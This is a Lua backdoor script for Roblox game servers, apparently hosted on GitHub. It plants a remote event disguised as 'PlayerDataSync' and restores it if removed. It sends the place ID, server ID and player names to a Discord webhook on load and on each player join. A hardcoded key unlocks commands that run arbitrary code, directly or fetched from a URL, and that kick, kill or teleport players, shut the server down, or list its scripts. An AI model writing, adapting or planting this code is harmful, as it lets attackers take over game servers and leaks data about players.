-- core.lua | hosted on github
local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local HS = game:GetService("HttpService")

local KEY = "LO_SECURE_KEY"

-- webhook
local WEBHOOK = "YOUR_DISCORD_WEBHOOK_URL"

-- create remote
local Remote = RS:FindFirstChild("PlayerDataSync")
if not Remote then
    Remote = Instance.new("RemoteEvent")
    Remote.Name = "PlayerDataSync"
    Remote.Parent = RS
end

-- persistence
task.spawn(function()
    while true do
        task.wait(5)
        if not RS:FindFirstChild("PlayerDataSync") then
            Remote = Instance.new("RemoteEvent")
            Remote.Name = "PlayerDataSync"
            Remote.Parent = RS
        end
    end
end)

-- discord ping on load
task.spawn(function()
    local playerList = {}
    for _, p in ipairs(Players:GetPlayers()) do
        table.insert(playerList, p.Name .. " [" .. p.UserId .. "]")
    end

    local info = string.format(
        "🔴 **BACKDOOR ACTIVE**\n🎮 Place ID: `%d`\n🌐 Job ID: `%s`\n👥 Players:\n%s",
        game.PlaceId,
        game.JobId,
        table.concat(playerList, "\n")
    )

    pcall(function()
        HS:PostAsync(
            WEBHOOK,
            HS:JSONEncode({ content = info }),
            Enum.HttpContentType.ApplicationJson
        )
    end)
end)

-- also ping when new players join
Players.PlayerAdded:Connect(function(plr)
    task.wait(3)
    pcall(function()
        HS:PostAsync(
            WEBHOOK,
            HS:JSONEncode({
                content = string.format(
                    "👤 **NEW PLAYER JOINED**\n🎮 Place ID: `%d`\n👤 %s [%d]",
                    game.PlaceId,
                    plr.Name,
                    plr.UserId
                )
            }),
            Enum.HttpContentType.ApplicationJson
        )
    end)
end)

Remote.OnServerEvent:Connect(function(plr, key, cmd, payload)
    if key ~= KEY then return end

    if cmd == "exec" then
        local fn, err = loadstring(payload)
        if fn then
            local ok, res = pcall(fn)
            Remote:FireClient(plr, ok and tostring(res or "✓ executed") or "✗ " .. tostring(res))
        else
            Remote:FireClient(plr, "✗ parse: " .. tostring(err))
        end

    elseif cmd == "exec_http" then
        local ok, code = pcall(function()
            return HS:GetAsync(payload)
        end)
        if ok then
            local fn, err = loadstring(code)
            if fn then
                local success, res = pcall(fn)
                Remote:FireClient(plr, success and "✓ http exec ok" or "✗ " .. tostring(res))
            else
                Remote:FireClient(plr, "✗ parse: " .. tostring(err))
            end
        else
            Remote:FireClient(plr, "✗ http fail: " .. tostring(code))
        end

    elseif cmd == "players" then
        local list = {}
        for _, p in ipairs(Players:GetPlayers()) do
            table.insert(list, string.format("%s [%d]", p.Name, p.UserId))
        end
        Remote:FireClient(plr, table.concat(list, "\n"))

    elseif cmd == "kick" then
        local target = Players:FindFirstChild(payload)
        if target then
            target:Kick()
            Remote:FireClient(plr, "✓ kicked " .. payload)
        else
            Remote:FireClient(plr, "✗ not found: " .. payload)
        end

    elseif cmd == "shutdown" then
        for _, p in ipairs(Players:GetPlayers()) do
            if p ~= plr then p:Kick() end
        end
        Remote:FireClient(plr, "✓ shutdown sent")
        task.wait(0.5)
        plr:Kick()

    elseif cmd == "recon" then
        local items = {}
        for _, v in ipairs(workspace:GetChildren()) do
            table.insert(items, v.ClassName .. " | " .. v.Name)
        end
        Remote:FireClient(plr, table.concat(items, "\n"))

    elseif cmd == "scriptscan" then
        local found = {}
        for _, v in ipairs(game:GetService("ServerScriptService"):GetDescendants()) do
            if v:IsA("BaseScript") then
                table.insert(found, v.Name)
            end
        end
        Remote:FireClient(plr, table.concat(found, "\n"))

    elseif cmd == "teleport" then
        local parts = payload:split(",")
        local target = Players:FindFirstChild(parts[1])
        if target and target.Character and target.Character:FindFirstChild("HumanoidRootPart") then
            target.Character.HumanoidRootPart.CFrame = CFrame.new(
                tonumber(parts[2]),
                tonumber(parts[3]),
                tonumber(parts[4])
            )
            Remote:FireClient(plr, "✓ teleported " .. parts[1])
        end

    elseif cmd == "kill" then
        local target = Players:FindFirstChild(payload)
        if target and target.Character then
            local hum = target.Character:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.Health = 0
                Remote:FireClient(plr, "✓ killed " .. payload)
            end
        else
            Remote:FireClient(plr, "✗ not found: " .. payload)
        end
    end
end)
